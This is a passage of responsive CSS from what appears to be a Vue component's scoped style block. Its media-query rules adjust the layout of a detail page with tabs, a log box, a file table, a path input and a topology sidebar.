  .side-topo .tnode > i {
    font-size: 15px;
  }
  .side-topo .tline {
    min-height: 18px;
  }
  .tl-label {
    top: 1px;
  }
  .quick-links {
    gap: 6px;
  }
  .ql {
    padding: 6px 10px;
  }
}

@media (max-width: 1100px) {
  /* 窄屏没有稳定视口高度：主区与侧栏回到自然文档流 */
  .detail-grid {
    flex: none;
  }
  .detail-main {
    display: block;
  }
  .detail-side {
    display: block;
  }
  .side-panel {
    margin-bottom: 14px;
  }
  .side-topo {
    display: block;
    min-height: 0;
  }
  .log-box {
    flex: none;
    height: 320px;
    min-height: 0;
  }
  .file-table {
    flex: none;
    min-height: 0;
  }
}

@media (max-width: 720px) {
  .detail-head {
    padding: 12px;
    gap: 10px;
  }
  .dh-main {
    flex-basis: 100%;
  }
  .dh-title {
    flex-wrap: wrap;
    gap: 6px 8px;
    font-size: 15px;
  }
  .dh-sub {
    line-height: 1.5;
    overflow-wrap: anywhere;
  }
  .tabs :deep(.el-tabs__content) {
    padding: 12px;
  }
  .tabs :deep(.el-tabs__item) {
    padding: 0 12px;
    font-size: 13px;
  }
  .cmd-actions {
    flex-wrap: wrap;
  }
  .log-head {
    flex-wrap: wrap;
    gap: 8px;
  }
  .log-box {
    height: 260px;
  }
  .file-bar {
    gap: 8px;
  }
  .path-input {
    width: 100%;
  }
  .path-line {
    flex-wrap: wrap;
    line-height: 1.5;
    word-break: break-all;
  }
  .spec-grid {
    grid-template-columns: repeat(2, minmax(0, 1fr));
  }
  .sleep-edit {
    margin-left: 0;
    margin-top: 6px;
  }
}

@media (max-width: 640px) {
  .info-dl {
    grid-template-columns: minmax(0, 1fr);
  }
}
</style>
